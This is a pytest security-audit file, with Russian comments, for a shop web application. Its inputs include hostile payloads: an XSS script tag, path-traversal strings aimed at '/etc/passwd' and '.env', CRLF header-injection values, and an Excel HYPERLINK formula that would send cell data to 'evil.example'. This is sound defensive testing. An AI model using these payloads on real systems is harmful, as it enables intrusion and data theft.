"""QA-SEC (аудит безопасности 10.12.2026): CORS, заголовки, адрес клиента за прокси (X-Forwarded-For), XSS на веб-страницах,
маскировка в отчётах об ошибках, проверка ввода, лимиты.
"""

from __future__ import annotations

import pytest
from starlette.requests import Request

from app.config import settings
from app.ratelimit import client_ip
from tests.conftest import confirm_age, login


def _req(peer: str, headers: dict[str, str]) -> Request:
    return Request({"type": "http", "method": "GET", "path": "/", "query_string": b"",
                    "headers": [(k.lower().encode(), v.encode()) for k, v in headers.items()], "client": (peer, 1)})


# ---------- CORS и заголовки ----------

def test_cors_does_not_allow_foreign_origin(client):
    r = client.options("/v1/me", headers={"Origin": "https://evil.example", "Access-Control-Request-Method": "GET",
                                          "Access-Control-Request-Headers": "authorization"})
    assert r.headers.get("access-control-allow-origin") not in ("*", "https://evil.example")
    r = client.get("/v1/health", headers={"Origin": "https://evil.example"})
    assert r.headers.get("access-control-allow-origin") not in ("*", "https://evil.example")
    assert r.headers.get("access-control-allow-credentials") != "true"


@pytest.mark.parametrize("path", ["/v1/health", "/privacy", "/admin", "/delete-account", "/v1/me"])
def test_security_headers_present(client, path):
    r = client.get(path)
    assert r.headers["x-content-type-options"] == "nosniff"
    assert r.headers["x-frame-options"] == "DENY"
    csp = r.headers["content-security-policy"]
    assert "script-src 'self'" in csp and "frame-ancestors 'none'" in csp and "unsafe-eval" not in csp


def test_no_cookies_are_set_by_auth(client):
    """Сессия — только Bearer-токен: cookie не выдаются (CSRF на API неприменим)."""
    outbox = settings.outbox_dir
    before = set(outbox.glob("*.eml")) if outbox.exists() else set()
    r = client.post("/v1/auth/email/start", json={"email": "cookie@example.com"})
    assert "set-cookie" not in r.headers
    code = sorted(set(outbox.glob("*.eml")) - before)[-1].read_text(encoding="utf-8").split("Ваш код: ")[1].split()[0]
    r = client.post("/v1/auth/email/verify", json={"email": "cookie@example.com", "code": code})
    assert "set-cookie" not in r.headers


# ---------- адрес клиента и подделка X-Forwarded-For ----------

def test_spoofed_xff_does_not_bypass_code_ip_limit(client, monkeypatch):
    monkeypatch.delenv("SATTI_TRUSTED_PROXIES", raising=False)
    codes = []
    for i in range(21):
        r = client.post("/v1/auth/email/start", json={"email": f"xff{i}@example.com"},
                        headers={"X-Forwarded-For": f"203.0.113.{i}", "X-Real-IP": f"198.51.100.{i}"})
        codes.append(r.status_code)
    assert codes[:20] == [202] * 20
    assert codes[20] == 429


def test_left_spoofed_hop_is_ignored_behind_trusted_proxy(monkeypatch):
    monkeypatch.setenv("SATTI_TRUSTED_PROXIES", "10.0.0.2")
    # клиент подставил «1.1.1.1», прокси дописал настоящий адрес справа
    assert client_ip(_req("10.0.0.2", {"X-Forwarded-For": "1.1.1.1, 203.0.113.50"})) == "203.0.113.50"


def test_compose_proxy_setting_distinguishes_clients(monkeypatch):
    monkeypatch.setenv("SATTI_TRUSTED_PROXIES", "caddy")  # как в deploy/docker-compose.yml
    caddy_ip = "172.18.0.3"  # адрес контейнера Caddy в сети docker
    # в сети docker имя сервиса caddy разрешается в адрес контейнера — здесь подменяем DNS
    import socket
    from app import ratelimit
    ratelimit._resolved.clear()
    real = socket.getaddrinfo
    monkeypatch.setattr(ratelimit.socket, "getaddrinfo",
                        lambda host, *a, **k: [(2, 1, 6, "", (caddy_ip, 0))] if host == "caddy" else real(host, *a, **k))
    a = client_ip(_req(caddy_ip, {"X-Forwarded-For": "203.0.113.1"}))
    b = client_ip(_req(caddy_ip, {"X-Forwarded-For": "198.51.100.2"}))
    assert a != b


# ---------- веб-страницы: XSS и перечисление аккаунтов ----------

def test_delete_account_form_escapes_email(client):
    payload = '"><script>alert(1)</script>@x.com'
    r = client.post("/delete-account/start", data={"email": payload})
    assert r.status_code == 200
    assert "<script>alert(1)</script>" not in r.text
    assert "&lt;script&gt;" in r.text


def test_delete_account_start_does_not_reveal_registration(client):
    login(client, "exists@example.com")
    a = client.post("/delete-account/start", data={"email": "exists@example.com"}).text
    b = client.post("/delete-account/start", data={"email": "nobody@example.com"}).text
    assert a.replace("exists@example.com", "X") == b.replace("nobody@example.com", "X")


def test_web_delete_confirm_wrong_code_does_not_delete(client):
    t = login(client, "webdel@example.com")
    client.post("/delete-account/start", data={"email": "webdel@example.com"})
    for _ in range(6):
        client.post("/delete-account/confirm", data={"email": "webdel@example.com", "code": "000000"})
    assert client.get("/v1/me", headers={"Authorization": f"Bearer {t['access_token']}"}).status_code == 200


def test_static_routes_have_no_path_traversal(client):
    for path in ("/admin.js/../../app/config.py", "/..%2f..%2fapp%2fconfig.py", "/admin/..%2F..%2F.env",
                 "/v1/kaspi/price/..%2F..%2F/x"):
        r = client.get(path)
        assert "SATTI_" not in r.text and "_load_env_file" not in r.text, path


# ---------- отчёты об ошибках и аналитика ----------

def test_client_error_report_masks_personal_data(client):
    from sqlalchemy.orm import Session as DbSession
    from sqlalchemy import select

    from app.db import engine
    from app.errorlog import AppError

    msg = "fail for buyer ivan@mail.kz +7 701 123 45 67 card 4111 1111 1111 1111 iin 900101300123"
    assert client.post("/v1/telemetry/errors", json={"where": "screen", "message": msg}).status_code == 202
    with DbSession(engine) as db:
        stored = db.scalar(select(AppError.message))
    for secret in ("ivan@mail.kz", "701 123 45 67", "4111 1111 1111 1111", "900101300123"):
        assert secret not in stored


@pytest.mark.xfail(strict=True, reason="QA-SEC-6: маскировка в отчётах об ошибках не скрывает токены: "
                                       "Bearer-токен из текста исключения клиента сохраняется в app_errors")
def test_client_error_report_masks_bearer_tokens(client):
    from sqlalchemy.orm import Session as DbSession
    from sqlalchemy import select

    from app.db import engine
    from app.errorlog import AppError

    tok = "Qm9ndXMtdG9rZW4tZm9yLXFhLXNlYy1hdWRpdC0xMjM0NTY"
    client.post("/v1/telemetry/errors", json={"where": "net", "message": f"401 Authorization: Bearer {tok}"})
    with DbSession(engine) as db:
        assert tok not in db.scalar(select(AppError.message))


def test_server_error_response_has_no_internals(client, monkeypatch):
    from app import api as api_module

    def boom(*a, **k):
        raise RuntimeError("secret-internal-detail /srv/app password=hunter2")

    monkeypatch.setattr(api_module, "get_app_config", boom)
    from fastapi.testclient import TestClient

    from app.main import app

    r = TestClient(app, raise_server_exceptions=False).get("/v1/app/config")
    assert r.status_code == 500
    assert "hunter2" not in r.text and "Traceback" not in r.text and "secret-internal" not in r.text


# ---------- проверка ввода ----------

def _owner(client, email):
    t = login(client, email)
    h = {"Authorization": f"Bearer {t['access_token']}"}
    confirm_age(client, h)
    shop = client.post("/v1/shops", headers=h, json={"name": "TZ", "timezone": "Asia/Almaty"}).json()["id"]
    return h, shop


def test_create_shop_rejects_bad_timezone(client):
    t = login(client, "tz0@example.com")
    h = {"Authorization": f"Bearer {t['access_token']}"}
    confirm_age(client, h)
    for tz in ("Mars/Olympus", "../../etc/passwd", "/etc/localtime"):
        assert client.post("/v1/shops", headers=h, json={"name": "x", "timezone": tz}).status_code == 422


@pytest.mark.xfail(strict=True, reason="QA-SEC-5: PATCH /shops/{id} не проверяет часовой пояс (POST проверяет) — "
                                       "после сохранения «../../etc/passwd» отчёты магазина падают с 500")
def test_patch_shop_rejects_bad_timezone(client):
    h, shop = _owner(client, "tz1@example.com")
    r = client.patch(f"/v1/shops/{shop}", headers=h, json={"timezone": "../../etc/passwd"})
    assert r.status_code == 422
    from fastapi.testclient import TestClient

    from app.main import app

    r = TestClient(app, raise_server_exceptions=False).get(f"/v1/shops/{shop}/overview?period=7d", headers=h)
    assert r.status_code != 500


@pytest.mark.parametrize("period", ["7d\r\nX-Injected: 1", "../../x", "2026-01-01..2026-13-40", "%0d%0aSet-Cookie:a=b"])
def test_export_period_cannot_inject_headers(client, period):
    h, shop = _owner(client, f"hdr{abs(hash(period)) % 10000}@example.com")
    r = client.get(f"/v1/shops/{shop}/exports/profit.xlsx", headers=h, params={"period": period})
    assert r.status_code == 422
    assert "x-injected" not in r.headers and "set-cookie" not in r.headers


def test_excel_export_neutralises_formulas(client):
    """Формулы из названий товаров (импорт, Kaspi) в выгрузке Excel не исполняются."""
    import io
    from datetime import datetime, timedelta, timezone

    from openpyxl import load_workbook
    from sqlalchemy.orm import Session as DbSession

    from app.db import engine
    from app.models import Order, OrderItem, Product

    h, shop = _owner(client, "formula@example.com")
    evil = '=HYPERLINK("http://evil.example/?"&A1,"x")'
    with DbSession(engine) as db:
        p = Product(shop_id=shop, sku="+SUM(1,1)", name=evil, category="@cmd")
        db.add(p)
        db.flush()
        o = Order(shop_id=shop, number="-2+3", status="completed", created_at=datetime.now(timezone.utc) - timedelta(days=1),
                  completed_at=datetime.now(timezone.utc) - timedelta(days=1))
        db.add(o)
        db.flush()
        db.add(OrderItem(order_id=o.id, shop_id=shop, product_id=p.id, qty=1, unit_price_minor=100000))
        db.commit()
    r = client.get(f"/v1/shops/{shop}/exports/profit.xlsx?period=30d", headers=h)
    assert r.status_code == 200
    wb = load_workbook(io.BytesIO(r.content))
    for ws in wb.worksheets:
        for row in ws.iter_rows():
            for cell in row:
                assert cell.data_type != "f", (ws.title, cell.coordinate, cell.value)
                if isinstance(cell.value, str):
                    assert not cell.value.startswith(("=", "+", "-", "@")), (ws.title, cell.value)


def test_trusted_proxy_cidr_and_spoofing(monkeypatch):
    """QA-SEC-1 (после исправления): подсеть в SATTI_TRUSTED_PROXIES; клиент не из прокси подделать адрес не может."""
    monkeypatch.setenv("SATTI_TRUSTED_PROXIES", "172.18.0.0/16")
    assert client_ip(_req("172.18.0.3", {"X-Forwarded-For": "203.0.113.1"})) == "203.0.113.1"
    assert client_ip(_req("203.0.113.9", {"X-Forwarded-For": "1.2.3.4"})) == "203.0.113.9"
    # цепочка: подделанный адрес слева, настоящий клиент добавлен прокси справа
    assert client_ip(_req("172.18.0.3", {"X-Forwarded-For": "1.2.3.4, 198.51.100.7"})) == "198.51.100.7"
